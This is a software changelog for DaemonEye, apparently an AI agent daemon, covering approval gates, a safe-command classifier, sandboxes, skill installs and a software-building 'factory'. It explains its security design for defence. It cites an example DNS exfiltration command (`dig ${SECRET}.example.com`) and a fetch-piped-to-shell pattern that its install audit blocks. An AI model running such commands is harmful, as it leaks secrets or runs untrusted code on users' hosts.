# Changelog

All notable changes to DaemonEye are documented here.

From 2.0 on, each milestone close is a minor release (M28 → 2.1.0, M29 →
2.2.0, …); fixes between closes are patch releases. See
`docs/dev/FACTORY.md` § Versioning.

## [Unreleased]

### Changed
- **With the sandbox off, a factory run starts only when you allow it.** The
  executor's commands would run on your host, as you, with nobody asked. Turn
  the sandbox on (`[sandbox] enabled = true`), or set `[factory.executor]
  allow_host = true`. A run that is under way parks at its next executor step
  or takeover. `daemoneye doctor` warns.

- The sandbox profile `factory` that is built in has half of the host's CPUs,
  from 2 to 8, and no longer the 2 of `[sandbox.limits]`.

### Fixed
- `await_agent_result` returns the result of a ghost whose runbook names no
  agent. It waited its full time. A job that is no ghost, or that is gone
  without a result, is an error within seconds. (#44)
- A shell that had ended could be read as alive for a moment, while the daemon
  was starting another process.

## [2.26.1] — 2026-12-30

### Fixed
- `daemoneye stop` returns once the daemon has exited. It said "Daemon
  stopped." while the daemon was still writing, so `daemoneye stop &&
  daemoneye daemon` could fail with "another daemon is already running".

## [2.26.0] — 2026-12-30 — M54 Factory foundations

DaemonEye runs a software development loop itself. You name a project and a
goal, or a milestone that you wrote. An architect plans it in phases, an
executor writes the code, the daemon runs the gates, and a reviewer judges
each commit. The run goes on in the background, stops for you where a person
has to decide, and leaves reviewed commits on a branch of its own. It never
merges or pushes. See the README's "Software factory" and, for what it
protects against and what not, `docs/security.md`. The retrospective is in
`docs/dev/milestones/M54-factory/README.md`.

### Added
- **`daemoneye factory`** and the chat's `/factory`: `new`, `add`,
  `start`, `status`, `show`, `answer`, `stop` and `check`. A project has a
  name, and no command needs a path or a run id.
- **The chat's `factory` tools:** `factory_status`, `factory_setup` and
  `factory_start`. Setup and start are asked every time, through the new
  `factory` approval gate. No tool answers a run's question.
- **Runs that ask.** A run parks for a scope, a protected document, a
  dependency, a blocker or a spent budget. The question reaches every chat,
  `daemoneye top` and the status bar. The project's page shows the evidence
  and what each answer does, and `top` takes the answer. A rate limit or a
  broken connection resumes by itself.
- **Restarts.** A run goes on after a daemon restart and repeats no finished
  step.
- **Sandboxes.** With `[sandbox] enabled`, every command of a run is in a
  Docker sandbox, with limits of the factory's own (`[factory.sandboxes]`) and
  a build cache for each repository. The checks can use cloud sandboxes. The
  built-in profile `factory` needs no setup. With the sandbox off, commands
  run on this host with a throwaway `HOME`.
- **`[factory]`** in `config.toml`, and `.daemoneye/factory.toml` in a
  repository, with presets for Rust, Go, Python and TypeScript.
- **A cost cap for each run:** `[factory] cost_cap_usd`, $5 by default, `0`
  for none.
- **Keys are tried before a start.** `daemoneye factory check` does the same
  on demand, and `doctor` has a `factory` row.
- `[[notifications.route]]` takes the source `factory`.

### Changed (behaviour)
- **Anthropic requests are cached:** tools, system prompt and history. Cache
  reads and writes are counted in `daemoneye costs`.
- **`api.openai.com` is spoken to through the Responses API,** which its newer
  models need for tools. Other OpenAI-compatible endpoints keep
  `/chat/completions`.

### Fixed
- A line of a diff in an approval panel, or of markdown, that has wide
  characters is broken by what the terminal draws, so none of it is out of
  sight.
- `daemoneye reload` names the changed keys of every section. It said
  "nothing changed" when only `[factory]` or `[skills]` had.

### Known issues
- The executor needs a local sandbox: it does not run in the cloud.
- #43 and #44 are still open (see 2.25.0).

## [2.25.0] — 2026-12-26 — M53 Hand-off

A chat is no longer held up by a long command. Quick commands still answer
inline. A foreground command still running after a short wait is handed
off: it keeps running in its shell, the chat is free at once, and its
result comes back by itself. A full-screen program is recognised by its
screen, and Ctrl-B hands off a running command at once. The retrospective
is in `docs/dev/milestones/M53-handoff/README.md`.

### Changed (behaviour)
- **Long foreground commands are handed off, not killed.** In an
  interactive chat, a `run_terminal_command` still running at
  `[shells] handoff_secs` (default 15, applied by `reload`) returns
  `still running in sN after Ns` with its output so far and a run id. A
  `timeout_secs` above that point means "wait this long, then hand off".
  - The command keeps running in the same shell. Its result arrives as a
    `[Background Task Completed]` message, which starts an auto-turn when
    the chat is idle.
  - `/stop <run id>` stops it. A stopped run reads `stopped with /stop`
    and ends cancelled, not failed.
- **Full-screen programs return once they have drawn.** A command whose
  shell switches to the alternate screen (codex, vim, less, top) is handed
  off as soon as its screen settles, without `interactive` set. The
  result shows the screen.
- **Background lines.** Each running `wait: false` or handed-off command
  shows as one dim line under the spinner row, naming where it runs:
  `⛭ matt@pinky:s7 cargo build 3m12s`, `⛭ matt@bender:s9 …` on a
  configured host, or `⛭ agent@sbx-chat:s3 …` in a sandbox. The ascii
  glyph set writes `bg:` for `⛭`. Only the command is cut to fit one row.
  The elapsed time counts from the command's start.
- **`top`** lists a handed-off run in WORKING as `live` while the daemon
  holds it, with its chat as `chat:<8 chars>`.

### Added
- **Ctrl-B** hands off the running foreground command at once
  (`Request::HandOffNow`, additive: no protocol bump). The running line
  shows the hint: `ctrl+b background`, or `ctrl+b ctrl+b background`
  inside tmux when Ctrl-B is the prefix (tmux passes the second press
  through).
- **`[shells] handoff_secs`**: the hand-off point, 0 turns it off.
- The base prompt and the `run_terminal_command` description explain the
  hand-off and say not to poll a handed-off command.

### Unchanged
- Ghost runs and `daemoneye ask` keep the plain wait, then Ctrl-C. A turn
  cancelled before the hand-off still interrupts its command.

### Known issues
- #43: `daemoneye ask` refuses every command (it has no session, so no
  PTY shell). This predates M53.
- #44: `await_agent_result` waits its full timeout on a ghost whose
  runbook names no agent.

## [2.24.0] — 2026-12-25 — M52 UX and quality of life

DaemonEye knows what it can do, says so accurately, and shows its work in
order. The agent reaches for its sandbox and config tools without being told.
The default prompt is a built-in base plus an editable role, and the new
`daemoneye` role describes a conductor that orchestrates shells, sandboxes,
Ghost Shells and other agents. Chat, `/help`, `top` and `status` were
rebuilt to be clear to read. The retrospective is in
`docs/dev/milestones/M52-ux/README.md`.

### Changed (behaviour)
- **The default role is `daemoneye`, not SRE.** `[ai] role` replaces
  `[ai] prompt`, and the daemon removes the old key itself. Everyone moves to
  `daemoneye`, including a config that named `sre`; `sre` still ships as
  a role, and an old `sre.toml` is left on disk unread.
- **Chat commands run in a sandbox by default** when `[sandbox] enabled`:
  one per-session `de-chat-<id>` sandbox (`[sandbox] chat`, default on;
  `chat_profile`, default `chat`), whose built-in profile uses the proxy
  network and allows exactly `deb.debian.org`, `dhi.io`, `github.com`,
  `**.github.com` and `**.githubusercontent.com`.
  - Routing is per command: an omitted `host` stays in the sandbox;
    `host: "localhost"` runs that one command on the daemon host, asked
    through the `sandbox_escape` gate. `[A]` on that prompt grants it for
    the session; YOLO, overrides and config `allow` still never skip it.
  - A failed command in the sandbox says how to reach the daemon host.
- **`config` and `sandboxes` tools are core**, sent with every request.
  The other deferred groups each say when to load them.
- **A running tool shows its name and elapsed time** (`run_terminal_command
  12s`) instead of a live tail; running background commands show one dim
  `bg:` line each above the prompt.
- **Sudo and shells are reused.** After one correct password, later sudo
  commands on that host run without a prompt while sudo's authorization
  lasts, and a password is typed only when sudo is waiting for one. One
  command's `set -e`, `exit` or `exec` no longer breaks the next.
- **`[hosts.local]` and `[hosts.localhost]` are load errors**: both names
  mean the daemon host. `open_shell` on the daemon's own hostname opens a
  local shell.

### Added
- **Text before tools.** In chat, everything the model wrote before a tool
  call is on screen before anything that call draws, and every tool call
  shows when it starts, with how an unasked one was approved (`safe`,
  session, config or YOLO).
- **Roles.** A built-in base prompt (tools, approvals, safety) under an
  editable role (identity and working style). `daemoneye prompts`, the chat's
  `/prompt` and the agent's `list_roles` / `write_role` / `delete_role`
  (the `prompts` gate, always asked with a diff) list, show, create, edit,
  delete and diff roles. A role switched mid-chat applies from the next turn.
  A named agent's `prompt` is now its ghost's role.
- **`[CAPABILITIES]`** in the context: the sandbox state and profiles, the
  chat sandbox, hosts and connected MCP servers, following a `reload`.
- **`/help` and Tab completion** from one command table: commands grouped by
  purpose, `/help <command>` usage, and completion of commands, shell ids,
  hosts, models, roles, skills, sessions, profiles and gates.
- **Sandbox tools:** `list_sandboxes` (read-only), `stop_sandbox` and
  `remove_sandbox` (always asked), acting only on this daemon's sandboxes.
  Per-profile `memory` and `cpus`, and `[sandbox] max_memory` (auto = half
  the host's RAM) refusing a local create that would pass it.
- **Shells are labelled where they run:** `<user>@sbx-<profile>:sN` in a
  sandbox, `user@host:sN` on a host, in the approval panel, chat and `top`.
- **`top` rebuilt.** NEEDS YOU first (firing alerts, failures, blocked
  programs), then chats in the status bar's style, what is working, jobs with
  their run history and next run, spend by hour and recent activity. It folds
  to the terminal, and Enter opens a run, alert, job, chat, a full section or
  a read-only view of a shell. A run whose process is gone is never shown as
  running, and a refresh does not re-read finished runs.
- **`status` rebuilt** on `top`'s data and rendering: problems first, zero
  counters hidden, plain text into a pipe, lifetime counters under `--all`.
- **Shipped example agents** are `architect` and `reviewer`.
- **The live prompt eval** (`tests/prompt_eval.rs`, on demand, bills):
  eighteen fixed requests, checking the first tool and, where it matters,
  where the command runs.

### Fixed
- A sandbox shell's foreground no longer reads `running <remote> (TUI)`
  (#40); an interactive launch is recorded as the shell's last command (#41);
  a shell whose host dies is no longer listed as live until the hourly reap
  (#42).
- `spawn_ghost_shell` named `agent: (default)` for a runbook's agent, and
  `await_agent_result` waited on the wrong mailbox.
- `top` and the chat bar disagreed on the turn number; a detached chat, a
  disabled webhook and a finished agent read as live.

## [2.23.0] — 2026-12-19 — M51 One approval gate

Every action DaemonEye asks you about now goes through one daemon-side
approval gate: one panel, one wire frame, and one `[approvals]` table that
sets each of the 24 gates to `ask`, `allow` or `deny`. Read-only commands
are approved by a safe-command classifier, and an explicit YOLO mode approves
the rest, up to a fixed floor. **Commands now default to `safe`:** a fresh
install asks for commands that 2.22.0 ran silently. The retrospective is in
`docs/dev/milestones/M51-approvals/README.md`.

### Changed (behaviour)
- **`commands = "safe"` is the default.** Read-only commands (`ls`,
  `uname`, `git status`, …) run unasked; every other non-sudo command asks.
  In 2.22.0 every non-sudo command ran unasked. Set `[approvals] commands =
  "allow"` to go back.
  - The classifier fails closed: a substitution, a redirection, an
    unresolved `$NAME` inside a word, a comment, a control character or an
    unclosed quote asks.
  - Network lookups (`dig`, `host`, `nslookup`, `ping`) are not safe:
    `dig ${SECRET}.example.com` would send a variable off the host.
  - In an untrusted repository a read-only `git` command can still run
    code the repository's config names (`core.fsmonitor`, `core.pager`).
- **No human, no approval.** A call that would ask is refused when nobody
  can answer: `daemoneye ask` and an auto-turn nobody is watching. The
  refusal names the gate and how to allow it.
- **Budgets count auto-approvals.** A call approved by `allow`, `safe` or
  YOLO counts against the per-turn, per-session and per-tool caps. Only a
  call a person answered is exempt, and once a budget is spent only a person
  can approve.
- **Session grants live in the daemon.** `[A]` grants and `/approvals`
  overrides survive `chat --resume` while the daemon runs. They are never
  written to disk, and a ghost never holds one.
- **The IPC protocol is bumped to 2.** One `ApprovalPrompt` /
  `ApprovalResponse` pair replaces the fourteen per-tool prompt frames.
  Restart the daemon and the clients together after upgrading.

### Added
- **`[approvals]` covers every gate.** One key per gate: `commands`,
  `sudo`, `remote_commands`, `remote_sudo`, `user_shell`, `new_hosts`,
  `sandbox_escape`, `file_edits`, `sudo_file_edits`, `scripts`,
  `runbooks`, `agents`, `deletes`, `schedules`, `ghost_spawn`, `mcp`,
  `sandbox_shells`, `sandbox_runs`, `sandbox_changes`, `fit`, `skills`,
  `kits`, `config` and `restart`.
  - Each is `ask`, `allow` or `deny` (`commands` and `remote_commands`
    also take `safe`), and a `reload` applies a change.
  - `deny` beats everything, YOLO included.
  - `[approvals.safe_commands] add` / `remove` tune the classifier.
  - The schema, the generated config reference and `config explain` cover
    every key.
- **One approval panel.** Every gate asks with the same panel: a title
  naming the gate, where the call runs, the subject or a coloured diff
  (Ctrl+O shows the whole diff), and `[Y]es` / `[A]pprove for <scope>` /
  `[N]o`, or a typed message to redirect. A command the classifier did not
  pass says why.
- **YOLO.** `daemoneye chat --yolo`, `/approvals yolo on` or `[approvals]
  yolo = true` approve every call that would otherwise ask.
  - The floor is still asked, and no setting lowers it: `restart_daemon`,
    a command to an unconfigured host, a ghost reaching outside its sandbox,
    credential prompts, and any change to `[approvals]` itself, so the AI
    can never widen its own gates.
  - A gate set to `deny` stays refused, and ghosts never inherit YOLO.
  - The status bar shows a red `YOLO` badge the whole time it is on.
- **`/approvals`** lists every gate with its mode, where the mode came
  from (`config`, `session`, `yolo` or `floor`) and the session's
  grants. `<gate> on|ask|off` overrides a gate for the session (never a
  config `deny`), `revoke <gate>` and `revoke all` forget grants, and
  `yolo on|off` toggles YOLO.
- **The status bar** draws the daemon's view of the grants: a command
  `allow` shows as a red `💻 cmds` grant.
- **An `approval` event** records every decision that did not ask: the
  gate, the tool, the session, the decision and its source, with a masked
  one-line subject.
- **`doctor` has an approvals row.** It warns while `yolo = true` is set.

### Removed
- `SessionApproval`, the client-side grant state, and the fourteen
  per-tool prompt frames. The `/approvals host` subcommand is gone:
  per-host grants come from the panel's `[A]`.

### Deprecated
- The boolean `[approvals]` form (`scripts = true`). It still loads, with
  a warning naming the string to write. `allow` on a floor gate refuses
  the config.

## [2.22.0] — 2026-12-17 — M50 Live sandboxes

M50 Live sandboxes lets the agent and the user launch a script, a command or a
coding agent (`claude`, `codex`, …) in an sbx sandbox built from a named
profile, then watch and drive it live like any PTY shell. Profiles gain the sbx
options they lacked, the UI around sandboxes is polished, and DaemonEye now
runs on sbx v0.57.0. The retrospective is in
`docs/dev/milestones/M50-live-sandboxes/README.md`.

### Added
- **Sandbox shells.** `open_shell` takes `sandbox: "<profile>"` and an
  optional `agent` (an sbx built-in agent such as `claude` or `codex`).
  - It opens a PTY shell in a fresh `de-shell-*` sandbox built from the
    profile.
  - The agent runs TUIs in it, reads its screen and types into it. You can
    `/attach` and drive it too.
  - The open is asked first, through a plain-language panel naming what the
    sandbox can reach. `[A]pprove for this profile` covers later opens.
  - The sandbox is torn down, with its egress logged, when its last shell
    ends.
  - Ghosts are refused, and cloud profiles too.
- **`/sandbox [profile] [agent]`** opens a sandbox shell you own and attaches
  to it. A bare `/sandbox` lists the live sandbox shells and the profiles.
  `/shells`, `top`, `list_shells` and the status bar (`📦 N sandboxes`) show
  which shells are sandboxed, and in which profile.
- **`run_sandbox`** (#37) runs one command in a fresh `de-run-*` sandbox from a
  named profile. It reports the exit code, blocked hosts, missing commands and
  paths, and the output, then removes the sandbox. It is asked on every call.
- **The `sandboxes` tool group** works on a sandbox shell's sandbox.
  - `inspect_sandbox` shows its state, size, kits, working directory and
    ports.
  - `publish_port` and `unpublish_port` publish to `127.0.0.1` only.
  - `save_template` saves the sandbox as an sbx template, stopping it first.
  - Each change is asked every time, and never covered by a session grant.
- **Profile options:**
  - `publish`;
  - non-secret `env` and `env_file`;
  - `workdir` and `user`, used on every exec;
  - `template` and `pull`;
  - `keep`: one `de-shell-keep-<profile>` sandbox that is stopped, never
    removed, when unused, and reused with its files;
  - `clone`: a kept sandbox's agent works on a private clone of a host Git
    repository.

  Cloud profiles gain `size = "included"`, `platform` and `volumes`. Every
  option is checked at load.
- **Attached mode.**
  - `[chat] attach_detach_key` (default `ctrl-]`).
  - `Ctrl-c` and `Ctrl-p` reach a full-screen program.
  - Shift-PgUp and Shift-PgDn scroll back.
- **A visible cursor** (`_`) in the chat input, the prompts, the panels and
  type-ahead. It sits on the right cell for wide characters, wrapped lines and
  hard newlines.

### Changed
- **sbx v0.57.0** is the measured contract, with fixtures under
  `tests/fixtures/sbx/v0.57.0/`. A cloud sandbox's size is sent as `--type`.
- **The startup gate's wait** runs under the turn's keepalive, after the cheap
  refusals (#35).
- **No more false unused warning.** The workspace check no longer calls a
  profile unused because no agent, runbook, host or job names it. Any profile
  can open a sandbox shell.

### Fixed
- The escape-parser residue in the chat transcript (#30).
- The `update_schedule` panel heading and the empty `⚙` line (#32).
- The M49 review nits (#36).
- A kept profile's panel and `open_shell` result no longer say the sandbox is
  removed.
- Shells ended by `save_template` are shown as exited at once.

### Known limits
- **Cloud egress (sbx v0.57.0, #38).** Under a governed `deny-all` cloud
  account policy, a cloud sandbox's create-time `--allow-network` has no
  effect, so a cloud profile's `proxy_allow` hosts are unreachable. The cloud
  live contract fails at its egress step until sbx fixes this.
- **Local custom secrets** are still not injected on sbx v0.55.0 to v0.57.0.

## [2.21.0] — 2026-12-15 — M49 Sandbox fitting

M49 Sandbox fitting lets the agent fit an sbx sandbox to one scheduled script
job or one runbook. It drafts a kit that grants exactly what the target needs,
trials the target in a throwaway sandbox, revises until the target runs, and
then binds the result behind one always-asked panel. sbx enforces every grant;
DaemonEye only drafts, trials and binds. DaemonEye now runs on sbx v0.56. The
retrospective is in `docs/dev/milestones/M49-sandbox-fitting/README.md`.

### Added
- **The `fit` tool group** (`load_tools(groups=["fit"])`; ghosts are refused
  both tools).
  - `trial_sandbox` takes a target and a draft. The target is
    `job:<id>` or `runbook:<name>`. The draft is a mixin kit and a profile
    fragment.
    - The draft is checked first: problems come back with no prompt.
    - The first trial of a target in a session asks once, naming its grants;
      later trials of that target do not. A session allows at most 10.
    - The script, or the runbook's ghost, runs once in a throwaway `de-fit-*`
      sandbox that is torn down on every path. A runbook's ghost runs in the
      sandbox only: calls outside it are refused and reported as needs.
    - The report gives the exit, blocked hosts, missing commands and paths, and
      needs, ending in `fit: works`, `fit: works once bound (<service>)` (only
      the credential is unproven) or `fit: not yet`.
  - `apply_sandbox_fit` binds a draft that passed a trial, unchanged, in the
    same session. It writes the kit (`~/.daemoneye/kits/<name>/`), the profile,
    the job's `sandbox` or the runbook's `profile:`, and the sbx credential
    binding (`~/.config/sbx/credentials.yaml`, which holds services and domains,
    never a value).
    - All of it is written or none, behind one always-asked panel that names
      every write and grant, and then the config reloads.
- **Profile mounts** (`[[sandbox.profile.<name>.mounts]]`): host directories
  passed as sbx workspaces, read-only unless `writable = true`, after an empty
  scratch primary workspace. `/`, `$HOME`, `~/.daemoneye` and sbx's own state
  are refused.
- **A runbook `profile:` frontmatter key**, which wins over the agent's
  `sandbox`. `profile: host` runs the runbook's ghost on the daemon host,
  unsandboxed.

### Changed
- **sbx v0.56.0** is the measured contract, with fixtures under
  `tests/fixtures/sbx/v0.56.0/`.
- **No sandbox before the startup sweep.** No sandbox, secret scope, workspace
  or trial is made until the startup sweep has run. A creator waits up to 120 s,
  then refuses with `sandbox unavailable:`.
- **doctor's secrets row** reports a global secret that a fitted kit's binding
  names as fitted, rather than as unused.
- **Scheduled script runs log their egress.** A run in an sbx sandbox now logs
  a `sandbox_egress` event before teardown, as ghost runs do (#33).

### Fixed
- A completed host `wait: false` run closes its dedicated shell, and an exited
  shell frees its per-owner cap slot at once (#27).
- A scheduled job refused because its sandbox is unavailable is recorded
  `not_started`, not as a failed run (#29).
- `write_runbook`'s approval diff compares whole files, so an unchanged
  frontmatter no longer shows as added (#34).
- A startup sweep that panics still opens the sandbox gate.

## [2.20.0] — 2026-12-13 — M48 Issue backlog

M48 Issue backlog closes the eight open GitHub issues (#14, #19, #20,
#22–#26). Long interactive work no longer holds the chat: the agent can
watch a TUI task in the background, end its turn, and pick up again by
itself when the result arrives. Scheduled jobs choose where they run.
The seeded prompt no longer drifts from the release. A sudo command goes
to the shell that already holds a live sudo session. A replaced binary
no longer breaks new shells. The retrospective is in
`docs/dev/milestones/M48-backlog/README.md`.

### Added
- **Auto-turns** (#14). When a background result arrives for a chat that
  is idle, the chat takes its turn by itself (`⚙ auto-turn — …`), and
  the agent carries on from the result.
  - The results that wake a chat: a `wait: false` completion, or a
    `background: true` watch or screen read.
  - If you are mid-typing, nothing is submitted. A note says your next
    message will see the result.
  - `[chat] max_auto_turns` (default 5; `0` turns auto-turns off) caps
    the chain. At the cap the chat shows one pause notice, and typing
    any message resets the count.
  - Each auto-turn is an ordinary `Request::Ask` (`auto: true`), with
    every budget and approval. A ghost session is never woken.
- **`background: true` on `watch_shell` and `read_shell_screen`** (#14).
  The call returns at once, and the result reaches only the asking
  session later, as a `[Background Watch Completed]` message.
  - `read_shell_screen` needs `wait_for` or `settle_ms` with it.
  - Ghosts are refused.
  - An unknown shell or an invalid pattern is refused at once.
  - A shell that goes away ends the watch with an `Error` notice.
- **A per-job `sandbox` field** for scheduled script jobs (#25):
  `inherit` (the default, today's behaviour), `host`, or a profile name.
  - `schedule_command` takes it, and its approval panel says where the
    job will run, naming the host case as unsandboxed.
  - The new approval-gated `update_schedule` tool, and `daemoneye
    schedule set <id> --sandbox …`, change an existing job's sandbox and
    nothing else. The CLI goes through a running daemon when there is
    one.
  - A warning at start, at reload and in `doctor` names the jobs that
    will run in a sandbox with no network.
- **`daemoneye prompts diff`** (non-zero exit when the copy differs) and
  **`prompts export`** (#20). `setup --overwrite-all` now shows the diff
  before it discards a modified prompt.
- **Sudo-session routing** (#26). sudo caches a credential per tty, and
  each PTY shell is its own tty, so DaemonEye records when sudo last
  succeeded in each shell.
  - A sudo command with no `shell` goes to this session's shell on that
    host whose sudo session is still live, so it asks for the password
    only once.
  - `[shells] sudo_window` (default 15 min) sets how long a session
    counts as live. Near the window's end, `sudo -n true` is probed
    first.
  - A busy or dedicated shell is never chosen.
  - `list_shells` and `[SHELLS]` show the live-sudo shell.
- **`script_write` and `agent_write` events** (#23). `write_script` and
  `create_agent` now leave an event like every other artifact write. A
  table test makes every artifact-mutating tool name its event.

### Changed
- **`create_agent` merges into an existing agent** (#24).
  - `read_namespaces`, `skills` and `tools` are now arguments, and an
    omitted field keeps its value.
  - The file is edited through `toml_edit`, so comments and key order
    survive.
  - The panel shows the real diff, and the result names the changed
    fields.
- **The seeded `etc/prompts/sre.toml` follows releases** (#20). The copy
  records the hash of the built-in prompt it was written from.
  - An unmodified copy upgrades itself at start.
  - A modified copy is kept, and flagged at start, at reload, in
    `doctor` and in `config check`.
- **The prompt's Discipline section** (#20). The agent says what it is
  about to do before it acts, and does not echo command output. It does
  not repeat an identical call in one turn. It retracts a wrong
  statement at once when evidence contradicts it. It asks the user once
  a reasonable search has not found a fact.

### Fixed
- **A replaced binary no longer breaks new shells** (#22).
  - Shell hosts are spawned from `/proc/self/exe`, the daemon's own
    binary, even after `cargo install` or an upgrade replaces the file.
  - The daemon logs a warning, and `doctor` warns: restart to pick up
    the new binary.
  - A scheduled job whose shell never started is recorded as
    `not_started` (a `Warning` carrying the whole error chain), not as a
    failed script, and stays out of the job-health accounting.
- **Hostile escapes in chat are inert** (#19). In model text, an OSC
  (window title, hyperlink), a non-SGR CSI such as `\e[?1049h` or
  `\e[2J`, and any other escape leave no residue and change nothing.
  SGR renders as cell colour, now including the standard and bright
  foregrounds, backgrounds, 256-colour and truecolor backgrounds,
  underline and reverse.

## [2.19.0] — 2026-12-10 — M47 Knowledge: Agent Skills

DaemonEye uses Agent Skills written for Claude Code, Hermes, OpenClaw and
other harnesses. You install a skill (or ask DaemonEye to) from a git
repository, a local directory or an archive URL. An always-asked approval
and a static audit stand in front of every install. The model sees a
catalog of installed skills and activates one when a task fits, and
DaemonEye can write its own skills in the same portable format. The
retrospective is in `docs/dev/milestones/M47-knowledge/README.md`.

### Added
- **`daemoneye skill`**: `list`, `info`, `check`, `install`, `update`
  and `remove`. No daemon is needed.
- **Install sources.**
  - A local directory.
  - A `.zip`, `.skill`, `.tar.gz` or `.tgz` file.
  - An https archive or `SKILL.md` URL, capped by `[skills]
    max_download_bytes`.
  - `owner/repo[/path…][@ref]` on GitHub, or any git URL. Hooks,
    submodules and the file protocol are off, and the commit is pinned.

  Each install is fetched into a quarantine, validated and audited, and
  shown as a plan before it is committed. `skills/.lock.json` records
  the source, commit or `sha256`, and a content hash. `skill update`
  refuses a locally modified skill unless you pass `--force`.
- **The install audit.** A `dangerous` finding refuses the install, with
  no override. Examples are a network fetch or decoded text piped to a
  shell (the ClawHavoc pattern), or an archive hidden inside the skill.
  Warnings are shown in the plan and kept in the lock.
- **Skills in the conversation.**
  - An `## Available Skills` catalog in the prompt, within `[skills]
    catalog_bytes`.
  - `activate_skill` (core) loads a skill's instructions, fills in its
    placeholders and lists its files. Inline `` !`cmd` `` is never run;
    it comes back `[not run: …]`.
  - Readiness (OS, binaries, environment variables) is reported, never
    a refusal.
  - Active skills survive compaction and restart.
- **The `skills` tool group.**
  - `list_skills`.
  - `install_skill`, `update_skill` and `remove_skill`, which always
    ask and show the plan and the `SKILL.md`.
  - `write_skill`, so DaemonEye can author a skill one file at a time
    behind the diff panel.
- **`/skills` and `/skill <name> [args]`** in chat.
- **Ghost skills.** A runbook's `skills:` and an agent's `skills` name
  what a Ghost Shell may use; empty means none. A sandboxed ghost's
  skill is staged into its sbx sandbox at `/de/skills/<name>/`.
- **Search and doctor.** Skills are in the artifact index and in
  `search_repository` (`skills`). `doctor` gains a skills row.
- **`[skills]`**: `enabled`, `catalog_bytes` and `max_download_bytes`.

### Security
- No skill field grants anything. `allowed-tools` is recorded as
  ignored. An OpenClaw `install[]` recipe is shown and never run. A
  skill's scripts run only through the normal command approval.

### Dependencies
- `serde-saphyr`, `sha2`, `zip`, `tar` and `flate2`.

## [2.18.1] — 2026-12-07

A patch for the three findings from M46's live chat check (phases
10a–10c in `docs/dev/milestones/M46-config/`).

### Fixed
- **Loaded tool groups survive a restart.** The groups a chat session
  pulled in with `load_tools` are saved with the session. They come back
  after `restart_daemon` or `daemoneye restart`, so the AI no longer
  loses a group in the middle of a task.
- **The value the daemon runs is visible while a restart is pending.**
  - `daemoneye config show` and `config get` mark a key that is waiting
    for a restart, and name the value the daemon is running now.
  - `explain_config_key` shows the running value, and config.toml's value
    too.
  - The new IPC request `ConfigRunning` carries the running values. It is
    an added variant, so the protocol version is unchanged.

### Added
- **`set_config_secret` `move_literal: true`** moves a secret already
  written as a literal in config.toml into `etc/secrets/<key>` (mode
  `0600`) and points the key at the file. Nothing is typed and the value
  never reaches the model. The edit is still always asked.
- **`daemoneye config set-secret KEY [--move-literal]`** stores a secret
  without a running daemon. The value is read from stdin, with echo off
  on a terminal, and never from the command line. It plans first, so a
  config that would be refused writes nothing. A refusal after the file
  is written restores the previous value.
- The five messages that told you to write a secret file by hand now
  name `daemoneye config set-secret <key>`.
## [2.18.0] — 2026-12-07 — M46 Configuration management

DaemonEye's configuration says what it means, and you no longer edit it
by hand. Ask DaemonEye in chat, or run `daemoneye config`; both go
through one validated edit path. **The config format breaks:** run
`daemoneye config check` after upgrading and fix what it reports. The
retrospective is in `docs/dev/milestones/M46-config/README.md`.

### Changed (breaking)
- **Strict config.** An unknown key is an error. The error names the
  file, line, column and key path, with a did-you-mean hint. Every
  problem is reported, not just the first.
- **Removed and renamed keys are refused** at their old path, and the
  error names the new spelling. Nothing is migrated automatically.
  `[execution]` is gone: commands always run in the daemon's PTY shells.
- **Typed values.** Durations and sizes are strings with a unit
  (`"10m"`, `"16MiB"`), not `_secs` or `_bytes` integers. Every choice
  is an enum.
- **Structural dependencies.** A key that only applies under another one
  is nested inside it: a model's `provider`, an MCP server's `stdio` or
  `http`, a sandbox profile's network and `cloud`, and a sandbox secret's
  source.
- **An agent names its sandbox profile explicitly.**

### Added
- **`daemoneye config`**: `check`, `show`, `explain`, `get`, `set`,
  `unset` and `schema`.
  - `set` and `unset` keep comments and order.
  - They refuse a result with an error and leave the file unchanged.
  - They write atomically, and a running daemon reloads.
  - `KEY[N]` replaces an array element, `N` = length appends one (a
    notification route, say), and `unset KEY[i]` removes one.
- **One check everywhere.** Daemon start, `reload`, `doctor`, the edit
  path and `config check` read one report. An error refuses start, and
  refuses a reload whole.
  - The workspace check covers agents (model, sandbox profile), runbook
    frontmatter (agent, hosts) and `[ai] prompt`. It reports, and never
    refuses.
- **Secrets.** A model's `api_key`, `webhook.secret` and MCP credentials
  take `{ env = "NAME" }`, `{ file = "…" }` or a literal. No rendering
  prints a value.
- **One schema.** The JSON Schema comes from the config types.
  - It carries each key's reload class (`x-reload`) and whether the key
    is a secret.
  - The configuration reference is generated from it.
  - Setup seeds `etc/config.schema.json`, so an editor completes and
    checks keys.
- **The agent configures itself.** The deferred `config` tool group:
  - `find_config_keys` and `explain_config_key`;
  - `set_config` and `unset_config`, which always ask, with the masked
    diff and whether the change applies now or after a restart;
  - `set_config_secret`: the value goes through a masked prompt into a
    0600 file and never reaches the model;
  - `restart_daemon`.

  Ghosts are refused all of them.
- **Self-restart.** `daemoneye restart` and the always-asked
  `restart_daemon` tool start a successor daemon and hand over. Shells,
  sandboxes, schedules and sessions survive. The chat reconnects and
  says which keys the restart applied. It refuses while the config has
  an error, or while a ghost run is in flight (unless you choose to
  cancel the runs).

### Changed
- `edit_file` no longer writes `config.toml`. `read_file` reads it with
  secrets masked, and refuses `etc/secrets/`.
- **No message tells you to edit config.toml.** Each names the key, and
  says to ask DaemonEye in chat or to run `daemoneye config set`.

## [2.17.0] — 2026-12-04 — M45 sbx support

`[sandbox] enabled = true` works again with the sbx CLI that ships
today (v0.55.0); issue #21. Sandboxes are built from sbx kits (spec v3),
and the AI can write those kits. Each sandbox gets only the secrets it
declares. Ghost runs and scheduled jobs can run in Docker cloud
sandboxes. The retrospective is in `docs/dev/milestones/M45-sbx/README.md`.

### Added
- **Kits.**
  - A sandbox profile names a workload kit (`kit`) and `mixins`.
  - A seeded, daemon-owned `daemoneye` mixin replaces the old root prep
    step.
  - A profile's kits are validated with `sbx kit validate`, and
    `daemoneye doctor` has a kits row.
- **Kit tools.**
  - `write_kit` and `delete_kit` (core): sbx validates a kit before you
    are asked. Every write is asked and never approved for the session.
  - `read_kit` and `list_kits` (deferred group `kits`).
- **Per-sandbox secrets** (`[[sandbox.profile.<name>.secrets]]`).
  - Service or custom secrets, from `from_env`, `command` or `ref`.
  - Each is set with `--sandbox <name>` before create. A `from_env`
    value goes to sbx on stdin, never in an argv or a log.
  - A failed set or create removes the scope's secrets and refuses the
    sandbox.
  - `sandbox status` lists secret names and scopes, never values.
  - Doctor warns about global sbx secrets and unset `from_env`
    variables.
